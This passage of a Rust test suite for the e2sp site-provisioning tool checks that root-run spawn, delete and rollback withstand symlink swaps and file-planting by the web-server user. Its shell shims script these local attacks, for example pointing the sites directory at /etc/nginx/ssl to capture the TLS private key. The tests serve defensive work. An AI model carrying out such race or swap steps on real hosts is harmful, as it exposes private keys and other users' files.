        fn drop(&mut self) {
            self.put_back();
            for (dir, uid, gid, mode) in self.0 {
                Self::set(dir, uid, gid, mode);
            }
        }
    }

    /// A user who is neither root nor the web server's; needs no account.
    const ALICE: u32 = 4242;

    /// Gives `path` to `owner`, closed to others with the permission bits `mode`.
    fn close(path: &std::path::Path, owner: u32, mode: u32) {
        use std::os::unix::fs::PermissionsExt;
        std::os::unix::fs::chown(path, Some(owner), Some(owner)).unwrap();
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap();
    }

    /// Creates the directory `path` of `owner` with mode 0700 and the file `key`
    /// (0600) in it.
    fn make_private_dir(path: &std::path::Path, owner: u32) {
        std::fs::create_dir(path).unwrap();
        std::fs::write(path.join("key"), "secret").unwrap();
        close(&path.join("key"), owner, 0o600);
        close(path, owner, 0o700);
    }

    /// Creates the file `name` of `owner` (0600) in the sites directory.
    fn make_private_file(name: &str, owner: u32) -> std::path::PathBuf {
        let path = std::path::Path::new(SITES_DIR).join(name);
        std::fs::write(&path, "<?php // secret").unwrap();
        close(&path, owner, 0o600);
        path
    }

    /// Runs a shell command as the web server user, who may move everything in
    /// the open sites directory.
    fn as_web_user(command: &str) {
        let out = std::process::Command::new("runuser")
            .args(["-u", "www-data", "--", "sh", "-c", command])
            .output()
            .unwrap();
        assert!(out.status.success(), "{command}: {out:?}");
    }

    /// `(uid, mode)` of `path`; `None` if nothing is there.
    fn owner_and_mode(path: impl AsRef<std::path::Path>) -> Option<(u32, u32)> {
        use std::os::unix::fs::MetadataExt;
        let meta = std::fs::symlink_metadata(path).ok()?;
        Some((meta.uid(), meta.mode() & 0o7777))
    }

    /// Asserts that a directory from [`make_private_dir`] is as it was.
    fn assert_private_dir_untouched(path: &std::path::Path, owner: u32) {
        assert_eq!(owner_and_mode(path), Some((owner, 0o700)), "{path:?}");
        assert_eq!(owner_and_mode(path.join("key")), Some((owner, 0o600)));
        let key = std::fs::read_to_string(path.join("key")).unwrap();
        assert_eq!(key, "secret");
    }

    /// Runs `e2sp <args>` with `script` as the program `name`, which gets
    /// `$TARGET`. It runs before the real program, `real`.
    fn e2sp_with_attack(
        args: &[&str],
        (name, real): (&str, &str),
        script: &str,
        target: &std::path::Path,
    ) -> std::process::Output {
        let (_dir, path) = urls_path_shim(name, &format!("{script}\nexec {real} \"$@\""));
        std::process::Command::new(env!("CARGO_BIN_EXE_e2sp"))
            .args(args)
            .env("PATH", path)
            .env("TARGET", target)
            .output()
            .unwrap()
    }

    /// Asserts that the document of a failed `--json` run names no command and
    /// says that something is left.
    fn assert_no_recovery(out: &std::process::Output) {
        let stdout = String::from_utf8_lossy(&out.stdout);
        for part in [r#""state":"partial""#, r#""recovery":[]"#] {
            assert!(stdout.contains(part), "{stdout}");
        }
    }

    /// Finding A1: `/var/www/html` becomes a link to `/etc/nginx/ssl` while the
    /// certificate is being installed, so the site root is the certificate
    /// directory. Its private key stays root's.
    #[test]
    #[ignore]
    fn test_open_swapped_sites_dir_never_gives_the_tls_key_away_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_swapped_sites_dir_never_gives_the_tls_key_away_as_root";
        if !fake_acme_or_skip(TEST) {
            return;
        }
        let Some(sites) = OpenSites::new(TEST) else {
            return;
        };
        let mut life = LifecycleCleanup::fresh("open-key.e2sp.test");
        let key = format!("{}/privkey.pem", life.site.ssl_root());
        // Runs after acme.sh, or there would be no key yet: hence no `exec`.
        let script = format!(
            "/usr/local/bin/acme.sh \"$@\" || exit\n\
             case \"$*\" in *--install-cert*) stat -c '%u %a' {key} >\"$0.key\"; {SWAP_SITES_DIR};; esac\n\
             exit"
        );
        let out = e2sp_with_attack(
            &["spawn", life.site.0, "--no-wp", "--ssl"],
            ("acme.sh", "false"),
            &script,
            std::path::Path::new("/etc/nginx/ssl"),
        );
        life.delete_site = true;
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            std::path::Path::new(SITES_DIR_MOVED).exists(),
            "no attack: {stderr}"
        );
        // The spawn fails and removes the certificate; if it did not, the key is root's.
        let left = owner_and_mode(&key);
        assert!(
            matches!(left, None | Some((0, 0o600))),
            "{left:?}: {stderr}"
        );
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(
            stderr.contains("'/var/www/html' is a symbolic link"),
            "{stderr}"
        );
        sites.put_back();
        e2sp_ok(&["delete", life.site.0, "--force"]);
        life.delete_site = false;
    }

    /// Finding A2: behind the link is a directory of root with the site's name.
    /// `delete` refuses before it changes anything, and works without the link.
    #[test]
    #[ignore]
    fn test_open_delete_never_removes_behind_a_swapped_sites_dir_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_delete_never_removes_behind_a_swapped_sites_dir_as_root";
        let Some(sites) = OpenSites::new(TEST) else {
            return;
        };
        let mut life = LifecycleCleanup::fresh("open-delete.e2sp.test");
        life.spawn(&["--no-wp"]);
        let outside = Outside::new();
        let private = outside.0.path().join(life.site.0);
        make_private_dir(&private, 0);
        sites.swap(outside.0.path());

        for args in [
            vec!["delete", life.site.0],
            vec!["update", life.site.0, "--wp"],
        ] {
            let stderr = e2sp_refused(&args);
            assert_private_dir_untouched(&private, 0);
            for part in ["'/var/www/html' is a symbolic link", "Nothing was changed."] {
                assert!(stderr.contains(part), "{stderr}");
            }
            // `/var/www` is open on purpose.
            assert!(!stderr.contains("chmod"), "{stderr}");
        }
        assert!(std::path::Path::new(&life.site.conf()).exists());
        // The files do not matter here, so the site can still be taken down.
        e2sp_ok(&["deactivate", life.site.0]);
        sites.put_back();
        life.delete();
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
    }

    /// Finding A3: `spawn` creates nothing, least of all a directory that others can
    /// write to, behind a link.
    #[test]
    #[ignore]
    fn test_open_spawn_never_creates_behind_a_swapped_sites_dir_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_spawn_never_creates_behind_a_swapped_sites_dir_as_root";
        let Some(sites) = OpenSites::new(TEST) else {
            return;
        };
        let mut life = LifecycleCleanup::fresh("open-spawn.e2sp.test");
        let outside = Outside::new();
        sites.swap(outside.0.path());
        let out = e2sp(&["spawn", life.site.0, "--no-wp"]);
        life.delete_site = out.status.success();
        outside.assert_untouched();
        assert_eq!(out.status.code(), Some(1), "{out:?}");
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
    }

    /// The link is planted during a spawn that then fails: the rollback leaves
    /// the directory behind it alone, and says that the site's own is left.
    #[test]
    #[ignore]
    fn test_open_rollback_never_removes_behind_a_swapped_sites_dir_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_rollback_never_removes_behind_a_swapped_sites_dir_as_root";
        let Some(sites) = OpenSites::new(TEST) else {
            return;
        };
        let mut life = LifecycleCleanup::fresh("open-rollback.e2sp.test");
        let outside = Outside::new();
        let private = outside.0.path().join(life.site.0);
        make_private_dir(&private, 0);
        let script = format!(
            "if [ -d /var/www/html/{} ] && [ ! -L /var/www/html ]; then {SWAP_SITES_DIR}; exit 1; fi",
            life.site.0
        );
        let args = ["spawn", life.site.0, "--no-wp", "--json"];
        let out = e2sp_with_attack(
            &args,
            ("nginx", "/usr/sbin/nginx"),
            &script,
            outside.0.path(),
        );
        life.delete_site = true;
        assert!(
            std::path::Path::new(SITES_DIR_MOVED).exists(),
            "no attack: {out:?}"
        );
        assert_private_dir_untouched(&private, 0);
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(
            stderr.contains("Failed to delete site directory"),
            "{stderr}"
        );
        // No `rm -r`: it would follow the link.
        assert_no_recovery(&out);
        sites.put_back();
        e2sp_ok(&["delete", life.site.0, "--force"]);
        life.delete_site = false;
    }

    /// Finding B1: a private dump of root, moved into the site during the spawn,
    /// stays root's; the warning names it.
    #[test]
    #[ignore]
    fn test_open_private_file_moved_into_a_site_stays_with_root_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_private_file_moved_into_a_site_stays_with_root_as_root";
        let Some(_sites) = OpenSites::new(TEST) else {
            return;
        };
        use std::os::unix::fs::PermissionsExt;
        let mut life = LifecycleCleanup::fresh("open-file.e2sp.test");
        let dump = std::path::PathBuf::from(format!("{SITES_DIR}/open-dump.sql"));
        std::fs::write(&dump, "root secret").unwrap();
        std::fs::set_permissions(&dump, std::fs::Permissions::from_mode(0o600)).unwrap();
        let script = format!(
            "[ ! -d /var/www/html/{0} ] || [ ! -e \"$TARGET\" ] || \
             runuser -u www-data -- mv \"$TARGET\" /var/www/html/{0}/",
            life.site.0
        );
        let args = ["spawn", life.site.0, "--no-wp", "--json"];
        let out = e2sp_with_attack(&args, ("nginx", "/usr/sbin/nginx"), &script, &dump);
        life.delete_site = out.status.success();
        remove_test_path(dump.to_str().unwrap());
        let moved = format!("{}/open-dump.sql", life.site.root());
        assert_eq!(owner_and_mode(&moved), Some((0, 0o600)), "{out:?}");
        let (stdout, stderr) = (
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr),
        );
        assert!(out.status.success(), "{stderr}");
        assert!(stderr.contains(&moved), "{stderr}");
        assert!(
            stdout.contains(r#""code":"files_not_handed_over""#),
            "{stdout}"
        );
        // Everything else was handed over.
        let page = owner_and_mode(format!("{}/index.html", life.site.root()));
        assert!(page.is_some_and(|(uid, _)| uid != 0), "{page:?}");
        life.delete();
    }

    /// Finding B2: a private directory of root, renamed to be the site root during
    /// the spawn, is neither handed over nor removed by the rollback, nor by `delete`.
    #[test]
    #[ignore]
    fn test_open_private_dir_renamed_to_a_site_stays_with_root_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_private_dir_renamed_to_a_site_stays_with_root_as_root";
        let Some(_sites) = OpenSites::new(TEST) else {
            return;
        };
        let mut life = LifecycleCleanup::fresh("open-dir.e2sp.test");
        let private = std::path::PathBuf::from(format!("{SITES_DIR}/open-private"));
        make_private_dir(&private, 0);
        let root = life.site.root();
        let script = format!(
            "[ ! -d {root} ] || [ ! -e \"$TARGET\" ] || \
             runuser -u www-data -- sh -c 'mv {root} {root}.old && mv -T \"$TARGET\" {root}'"
        );
        let args = ["spawn", life.site.0, "--no-wp", "--json"];
        let out = e2sp_with_attack(&args, ("nginx", "/usr/sbin/nginx"), &script, &private);
        let renamed = std::path::Path::new(&root);
        assert!(!private.exists(), "no attack: {out:?}");
        assert_private_dir_untouched(renamed, 0);
        assert_eq!(out.status.code(), Some(1), "{out:?}");
        assert_no_recovery(&out);
        let stderr = e2sp_refused(&["delete", life.site.0, "--force"]);
        assert!(
            stderr.contains("is closed to others and does not belong to www-data"),
            "{stderr}"
        );
        assert_private_dir_untouched(renamed, 0);
        for left in [root.clone(), format!("{root}.old")] {
            std::fs::remove_dir_all(left).unwrap();
        }
        life.delete_site = false;
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
    }

    /// The script of a `curl` for [`e2sp_with_attack`] that runs `before` and then
    /// delivers a tiny "WordPress" of `wp-content` and `files`.
    fn offline_wordpress(before: &str, files: &str) -> String {
        format!(
            "case \" $* \" in *' --output '*) ;; *) exec /usr/bin/curl \"$@\" ;; esac\n\
             {before}\n\
             while [ \"$1\" != --output ]; do shift; done\n\
             mkdir -p \"$0.d/wordpress/wp-content\"\n\
             for file in {files}; do echo '<?php' >\"$0.d/wordpress/$file\"; done\n\
             exec tar -czf \"$2\" --mode=0777 -C \"$0.d\" wordpress"
        )
    }

    /// Files of a "WordPress" that e2sp accepts.
    const WP_FILES: &str = "index.php wp-config-sample.php";

    /// Runs `e2sp <args>` with [`offline_wordpress`] of `before` and `files`.
    fn e2sp_offline(args: &[&str], before: &str, files: &str) -> std::process::Output {
        let script = offline_wordpress(before, files);
        e2sp_with_attack(args, ("curl", "false"), &script, std::path::Path::new(""))
    }

    /// A private file planted as `wp-config-sample.php` during a spawn: its content
    /// never gets into `wp-config.php`, which the web server user reads.
    #[test]
    #[ignore]
    fn test_open_private_sample_never_gets_into_wp_config_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_private_sample_never_gets_into_wp_config_as_root";
        let Some(_sites) = OpenSites::new(TEST) else {
            return;
        };
        for owner in [ALICE, 0] {
            let mut life = LifecycleCleanup::fresh("open-sample.e2sp.test");
            let secret = make_private_file("open-secret", owner);
            let root = life.site.root();
            // The archive has no sample, so the planted one stays.
            let plant = format!(
                "runuser -u www-data -- mv {} {root}/wp-config-sample.php",
                secret.display()
            );
            let out = e2sp_offline(&["spawn", life.site.0], &plant, "index.php");
            life.delete_site = out.status.success();
            assert!(!secret.exists(), "no attack: {out:?}");
            let config = std::fs::read_to_string(format!("{root}/wp-config.php"));
            assert!(
                !config.is_ok_and(|text| text.contains("secret")),
                "the secret of {owner} was copied"
            );
            assert_eq!(out.status.code(), Some(1), "{out:?}");
            let stderr = String::from_utf8_lossy(&out.stderr);
            let refusal = "wp-config-sample.php' is closed to others and does not belong to";
            assert!(stderr.contains(refusal), "{stderr}");
            assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
        }
    }

    /// Alice's private file, moved into a site before `update --wp`, stays hers;
    /// the warning names it, and no command for root that goes by path.
    #[test]
    #[ignore]
    fn test_open_file_of_another_user_is_not_handed_over_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_file_of_another_user_is_not_handed_over_as_root";
        let Some(_sites) = OpenSites::new(TEST) else {
            return;
        };
        let mut life = LifecycleCleanup::fresh("open-alice.e2sp.test");
        life.spawn(&["--no-wp"]);
        let file = make_private_file("open-alice.txt", ALICE);
        let moved = format!("{}/open-alice.txt", life.site.root());
        as_web_user(&format!("mv {} {moved}", file.display()));

        let out = e2sp_offline(&["update", life.site.0, "--wp", "--json"], "", WP_FILES);
        assert_eq!(owner_and_mode(&moved), Some((ALICE, 0o600)), "{out:?}");
        assert!(out.status.success(), "{out:?}");
        let stdout = String::from_utf8_lossy(&out.stdout);
        let stderr = String::from_utf8_lossy(&out.stderr);
        let code = r#""code":"files_not_handed_over""#;
        assert!(stdout.contains(code), "{stdout}");
        assert!(stderr.contains(&moved), "{stderr}");
        assert!(!stderr.contains("chown"), "{stderr}");
        life.delete();
    }

    /// A static site whose root an admin has closed: the web server gets in through
    /// the group.
    fn spawn_with_closed_root(site: &'static str) -> LifecycleCleanup {
        let mut life = LifecycleCleanup::fresh(site);
        life.spawn(&["--no-wp"]);
        OpenSites::set(&life.site.root(), 0, 33, 0o2770);
        life
    }

    /// A private site root is refused before anything is installed where others can
    /// have moved it there.
    #[test]
    #[ignore]
    fn test_open_private_site_root_is_refused_before_the_install_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_private_site_root_is_refused_before_the_install_as_root";
        let Some(_sites) = OpenSites::new(TEST) else {
            return;
        };
        let mut life = spawn_with_closed_root("open-closed.e2sp.test");
        let root = life.site.root();
        let out = e2sp_offline(&["update", life.site.0, "--wp"], "", WP_FILES);
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(!std::path::Path::new(&root).join("index.php").exists());
        assert!(!database_exists(&life.site.db_name()));
        for part in ["is closed to others", "WordPress was not installed"] {
            assert!(stderr.contains(part), "{stderr}");
        }
        // It is the site's own after all.
        OpenSites::set(&root, 33, 33, 0o777);
        life.delete();
    }

    /// The same site root is accepted where only root could have put it there.
    #[test]
    #[ignore]
    fn test_open_private_site_root_works_in_a_closed_sites_dir_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_private_site_root_works_in_a_closed_sites_dir_as_root";
        let Some(_sites) = OpenSites::new(TEST) else {
            return;
        };
        for dir in [WWW_DIR, SITES_DIR] {
            OpenSites::set(dir, 0, 0, 0o755);
        }
        let mut life = spawn_with_closed_root("open-group.e2sp.test");
        let out = e2sp_offline(&["update", life.site.0, "--wp"], "", WP_FILES);
        assert!(out.status.success(), "{out:?}");
        assert_eq!(owner_and_mode(life.site.root()), Some((33, 0o2770)));
        life.delete();
    }

    /// The site root becomes private during the download, as if another directory
    /// had been moved there: the hand-over refuses it, and the text has no command
    /// that would give it away by path.
    #[test]
    #[ignore]
    fn test_open_refused_hand_over_suggests_no_chown_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_refused_hand_over_suggests_no_chown_as_root";
        let Some(_sites) = OpenSites::new(TEST) else {
            return;
        };
        let mut life = LifecycleCleanup::fresh("open-refused.e2sp.test");
        life.spawn(&["--no-wp"]);
        let root = life.site.root();
        // The group lets the extraction, which runs as www-data, work.
        let before = format!("chown root:www-data {root}; chmod 2770 {root}");
        let args = ["update", life.site.0, "--wp", "--json"];
        let out = e2sp_offline(&args, &before, WP_FILES);
        assert_eq!(owner_and_mode(&root), Some((0, 0o2770)), "{out:?}");
        assert_eq!(out.status.code(), Some(1), "{out:?}");
        assert_no_recovery(&out);
        let stdout = String::from_utf8_lossy(&out.stdout);
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(stderr.contains("Failed to set site directory ownership"));
        for text in [stdout, stderr] {
            assert!(text.contains("is closed to others"), "{text}");
            assert!(!text.contains("chown"), "{text}");
        }
        // It is the site's own after all.
        OpenSites::set(&root, 33, 33, 0o777);
        life.delete();
    }

    /// `delete` of a complete site whose root was replaced by a private directory of
    /// `owner`: that stays, everything else goes, and `recovery` is empty, as a
    /// repeat is refused.
    fn delete_with_private_root(test: &str, site: &'static str, owner: u32) {
        if !fake_acme_or_skip(test) {
            return;
        }
        let Some(_sites) = OpenSites::new(test) else {
            return;
        };
        let mut life = LifecycleCleanup::fresh(site);
        let out = e2sp_offline(&["spawn", site, "--ssl"], "", WP_FILES);
        life.delete_site = out.status.success();
        assert!(out.status.success(), "{out:?}");
        let private = std::path::Path::new(SITES_DIR).join("open-private");
        make_private_dir(&private, owner);
        let root = life.site.root();
        as_web_user(&format!(
            "mv {root} {root}.old && mv -T {} {root}",
            private.display()
        ));

        let out = e2sp(&["delete", site, "--json"]);
        let root_dir = std::path::Path::new(&root);
        assert_private_dir_untouched(root_dir, owner);
        assert_eq!(out.status.code(), Some(1), "{out:?}");
        assert_eq!(life.site.site_leftovers(), std::slice::from_ref(&root));
        assert!(!std::path::Path::new(&life.site.acme_conf()).exists());
        let stdout = String::from_utf8_lossy(&out.stdout);
        for step in [
            "nginx_config",
            "acme_registration",
            "ssl_directory",
            "database",
        ] {
            let removed = format!(r#""step":"{step}","status":"removed""#);
            assert!(stdout.contains(&removed), "{stdout}");
        }
        assert_no_recovery(&out);
        // The command that is not suggested.
        let stderr = e2sp_refused(&["delete", site, "--force"]);
        assert!(stderr.contains("is closed to others"), "{stderr}");
        assert_private_dir_untouched(root_dir, owner);

        // Once a person has taken the directory away, nothing is left to do.
        for left in [root.clone(), format!("{root}.old")] {
            std::fs::remove_dir_all(left).unwrap();
        }
        life.delete();
        remove_test_path(&life.site.acme_dir());
    }

    /// See [`delete_with_private_root`].
    #[test]
    #[ignore]
    fn test_open_delete_keeps_only_a_private_dir_of_root_as_root() {
        let _root = root_test_lock();
        let test = "test_open_delete_keeps_only_a_private_dir_of_root_as_root";
        delete_with_private_root(test, "open-delroot.e2sp.test", 0);
    }

    /// See [`delete_with_private_root`].
    #[test]
    #[ignore]
    fn test_open_delete_keeps_only_a_private_dir_of_another_user_as_root() {
        let _root = root_test_lock();
        let test = "test_open_delete_keeps_only_a_private_dir_of_another_user_as_root";
        delete_with_private_root(test, "open-delalice.e2sp.test", ALICE);
    }

    /// A site directory that the rollback cannot remove, as www-data has filled it
    /// with more levels than e2sp may open: `recovery` has no `rm -r`, which would
    /// follow a link planted after the run.
    #[test]
    #[ignore]
    fn test_open_recovery_has_no_rm_for_the_site_directory_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_recovery_has_no_rm_for_the_site_directory_as_root";
        let Some(_sites) = OpenSites::new(TEST) else {
            return;
        };
        let mut life = LifecycleCleanup::fresh("open-deep.e2sp.test");
        let root = life.site.root();
        let levels = "d/".repeat(200);
        let (_dir, path) = urls_path_shim(
            "nginx",
            &format!(
                "[ ! -d {root} ] || {{ runuser -u www-data -- mkdir -p {root}/{levels}; exit 1; }}\n\
                 exec /usr/sbin/nginx \"$@\""
            ),
        );
        let out = std::process::Command::new("sh")
            .args(["-c", "ulimit -n 100 && exec \"$@\"", "sh"])
            .arg(env!("CARGO_BIN_EXE_e2sp"))
            .args(["spawn", life.site.0, "--no-wp", "--json"])
            .env("PATH", path)
            .output()
            .unwrap();
        life.delete_site = true;
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(stderr.contains("Too many open files"), "{stderr}");
        assert!(std::path::Path::new(&root).exists());
        assert_no_recovery(&out);
        // With the usual limit it can be removed.
        e2sp_ok(&["delete", life.site.0, "--force"]);
        life.delete_site = false;
    }

    /// The whole life of a WordPress site with the modes of e2eQA. The umask makes
    /// what root writes private: e2sp's own files are handed over all the same.
    #[test]
    #[ignore]
    fn test_open_sites_dir_normal_life_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_sites_dir_normal_life_as_root";
        let Some(_sites) = OpenSites::new(TEST) else {
            return;
        };
        for args in [&[][..], &["--no-wp"]] {
            let mut life = LifecycleCleanup::fresh("open-life.e2sp.test");
            life.spawn_with_umask("077", args);
            if args.is_empty() {
                assert_serves_wp_installer(life.site.0);
            } else {
                assert_serves_static_index(life.site.0);
                e2sp_ok(&["update", life.site.0, "--wp"]);
                assert_serves_wp_installer(life.site.0);
            }
            for name in ["", "wp-config.php", "wp-content", "wp-content/uploads"] {
                let owner = owner_and_mode(format!("{}/{name}", life.site.root()));
                assert!(owner.is_some_and(|(uid, _)| uid != 0), "{name}: {owner:?}");
            }
            life.delete();
            assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
        }
    }

    /// An admin's own link in the place of `/var/www/html`, in a `/var/www` that
    /// only root can write to, is followed by every command.
    #[test]
    #[ignore]
    fn test_open_admin_link_for_the_sites_dir_works_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_open_admin_link_for_the_sites_dir_works_as_root";
        let Some(sites) = OpenSites::new(TEST) else {
            return;
        };
        // A closed place outside /tmp, as an admin would choose.
        let data = std::path::Path::new("/srv/e2sp-open-data");
        std::fs::create_dir(data).unwrap();
        sites.swap(data);
        OpenSites::set(WWW_DIR, 0, 0, 0o755);
        let mut life = LifecycleCleanup::fresh("open-admin.e2sp.test");
        life.spawn(&["--no-wp"]);
        assert!(data.join(life.site.0).join("index.html").exists());
        e2sp_ok(&["update", life.site.0, "--wp"]);
        assert_serves_wp_installer(life.site.0);
        let config = owner_and_mode(data.join(life.site.0).join("wp-config.php"));
        assert!(config.is_some_and(|(uid, _)| uid != 0), "{config:?}");
        life.delete();
        std::fs::remove_dir(data).unwrap(); // Fails unless it is empty.
    }

    // ===== END open sites directory =====

    // ===== BEGIN early spawn refusals: SSL directory or database exists =====
    // Domains `early-*.e2sp.test`. Reuses the P6.3-P6.6 helpers.

    /// What a refused `spawn` could have changed: the listings of the three
    /// directories it creates things in (whole host), and the content of the
    /// site's own SSL directory and database.
    #[derive(Debug, PartialEq)]
    struct EarlyState {
        conf_d: Vec<String>,
        sites: Vec<String>,
        ssl: Vec<String>,
        ssl_content: Vec<(String, u32, u32, u32, Vec<u8>)>,
        database: Option<String>,
        granted: bool,
    }

    impl EarlyState {
        /// Reads the state around `site`.
        fn read(site: &SslTestSite) -> Self {
            Self {
                conf_d: tree_listing("/etc/nginx/conf.d"),
                sites: tree_listing("/var/www/html"),
                ssl: tree_listing("/etc/nginx/ssl"),
                ssl_content: ssl_content(&site.ssl_root()),
                database: database_dump(&site.db_name()),
                granted: wordpress_grant_exists(&site.db_name()),
            }
        }
    }

    /// `(path, mode, uid, gid, bytes)` of `path` and, if it is a directory,
    /// of each entry in it, sorted; the bytes of a symlink are its target,
    /// of a directory none. Empty if nothing is there.
    fn ssl_content(path: &str) -> Vec<(String, u32, u32, u32, Vec<u8>)> {
        use std::os::unix::ffi::OsStringExt;
        use std::os::unix::fs::MetadataExt;
        let Ok(meta) = std::fs::symlink_metadata(path) else {
            return Vec::new();
        };
        let mut children = Vec::new();
        let bytes = if meta.is_symlink() {
            std::fs::read_link(path)
                .unwrap()
                .into_os_string()
                .into_vec()
        } else if meta.is_dir() {
            for entry in std::fs::read_dir(path).unwrap() {
                children.extend(ssl_content(entry.unwrap().path().to_str().unwrap()));
            }
            Vec::new()
        } else {
            std::fs::read(path).unwrap()
        };
        children.sort();
        let own = (path.into(), meta.mode(), meta.uid(), meta.gid(), bytes);
        std::iter::once(own).chain(children).collect()
    }

    /// SQL creating database `name` with table `owned` and one row.
    fn foreign_database_sql(name: &str) -> String {
        format!(
            "CREATE DATABASE {name} CHARACTER SET latin1; CREATE TABLE {name}.owned (v TEXT); INSERT INTO {name}.owned VALUES ('keep me')"
        )
    }

    /// Definition of database `name`, and definition and rows of its table
    /// `owned` ([`foreign_database_sql`]); `None` if it does not exist.
    fn database_dump(name: &str) -> Option<String> {
        database_exists(name).then(|| {
            let sql = format!(
                "SHOW CREATE DATABASE {name}; SHOW TABLES FROM {name}; SHOW CREATE TABLE {name}.owned; SELECT * FROM {name}.owned"
            );
            let out = db_client().args(["-N", "-e", &sql]).output().unwrap();
            assert!(
                out.status.success(),
                "{}",
                String::from_utf8_lossy(&out.stderr)
            );
            String::from_utf8(out.stdout).unwrap()
        })
    }

    /// Drops a database the test itself made, on drop (also after a panic).
    struct DropDatabase(String);

    impl Drop for DropDatabase {
        /// `DROP DATABASE IF EXISTS` (best effort, reported).
        fn drop(&mut self) {
            if !sql_exec(&format!("DROP DATABASE IF EXISTS {}", self.0)) {
                eprintln!("cleanup failed: drop database {} manually", self.0);
            }
        }
    }

    /// An [`urls_path_shim`] for `program` that runs the shell command
    /// `before` and then the real program with the same arguments.
    fn early_shim(program: &str, before: &str) -> (tempfile::TempDir, String) {
        let out = std::process::Command::new("sh")
            .args(["-c", &format!("command -v {program}")])
            .output()
            .unwrap();
        let real = String::from_utf8(out.stdout).unwrap();
        assert!(real.starts_with('/'), "{program}: {real:?}");
        urls_path_shim(program, &format!("{before}\nexec {} \"$@\"", real.trim()))
    }

    /// `spawn --ssl` with a directory, a file or a dangling symlink at the
    /// SSL path (WordPress or static): refused before acme.sh is asked for
    /// anything, naming path and removal; host state byte-identical. Without
    /// `--ssl` the path is not in the way and stays untouched. Once removed
    /// as the message says, `spawn --ssl` works.
    #[test]
    #[ignore]
    fn test_early_spawn_refuses_existing_ssl_path_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_early_spawn_refuses_existing_ssl_path_as_root") {
            return;
        }
        let site = SslTestSite("early-ssl.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        let path = site.ssl_root();
        assert!(std::fs::symlink_metadata(&path).is_err(), "{path} exists");
        let path_guard = RemoveOnDrop(path.clone());
        let make_dir = || {
            std::fs::create_dir(&path).unwrap();
            std::fs::write(format!("{path}/fullchain.pem"), "foreign\0cert").unwrap();
        };
        let kinds: [(&str, &dyn Fn()); 3] = [
            ("dangling symlink", &|| {
                std::os::unix::fs::symlink("/nonexistent/e2sp-early", &path).unwrap()
            }),
            ("file", &|| std::fs::write(&path, "foreign").unwrap()),
            ("directory", &make_dir),
        ];
        for (kind, make) in kinds {
            remove_test_path(&path);
            make();
            let before = EarlyState::read(&site);
            for args in [&["--ssl", "--no-wp"][..], &["--ssl"], &["--ssl", "--setup"]] {
                let log = AcmeCallLog::new(&site);
                let out = cmd!()
                    .args(["spawn", site.0])
                    .args(args)
                    .env(FAKE_ACME_LOG_ENV, &log.0)
                    .output()
                    .unwrap();
                cleanup.delete_site = out.status.success();
                let stderr = String::from_utf8_lossy(&out.stderr);
                assert_eq!(out.status.code(), Some(1), "{kind} {args:?}: {stderr}");
                for expected in [
                    format!("SSL directory '{path}' already exists"),
                    "Nothing was changed".to_string(),
                    format!("sudo rm -r {path}\n"),
                ] {
                    assert!(stderr.contains(&expected), "{kind} {args:?}: {stderr}");
                }
                assert!(!stderr.contains("reverting"), "{stderr}");
                assert_eq!(EarlyState::read(&site), before, "{kind} {args:?}");
                let calls = log.calls();
                for command in ["--issue", "--install-cert", "--remove"] {
                    assert!(!calls.contains(command), "{kind} {args:?}: {calls}");
                }
            }
        }

        let content = ssl_content(&path);
        let out = e2sp(&["spawn", site.0, "--no-wp"]);
        cleanup.delete_site = out.status.success();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        assert_eq!(ssl_content(&path), content, "spawn without --ssl");
        std::fs::rename(&path, format!("{path}.parked")).unwrap(); // keep it from `delete`
        let _parked_guard = RemoveOnDrop(format!("{path}.parked"));
        e2sp_ok(&["delete", site.0]);
        cleanup.delete_site = false;

        // From here on the path is the spawned site's, removed by `delete`.
        drop(path_guard);
        let log = AcmeCallLog::new(&site);
        e2sp_ssl_ok(&["spawn", site.0, "--ssl", "--no-wp"], &log, &mut cleanup);
        assert_ssl_installed(&site);
        https_get(&site, 200);
    }

    /// A WordPress `spawn` (plain, `--setup`) of a name whose database exists
    /// but belongs to no configured site: refused before the download, naming
    /// the database and how to drop only it; database, rows, grants and host
    /// state unchanged. Once it is dropped, `spawn` works.
    #[test]
    #[ignore]
    fn test_early_spawn_refuses_existing_database_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("early-db.e2sp.test");
        let db = life.site.db_name();
        let foreign = DropDatabase(db.clone());
        assert!(sql_exec(&foreign_database_sql(&db)));
        let before = EarlyState::read(&life.site);

        for args in [
            &["spawn", life.site.0][..],
            &["spawn", life.site.0, "--setup"],
        ] {
            let stderr = e2sp_refused(args);
            for expected in [
                format!("database '{db}' already exists"),
                "Nothing was changed".to_string(),
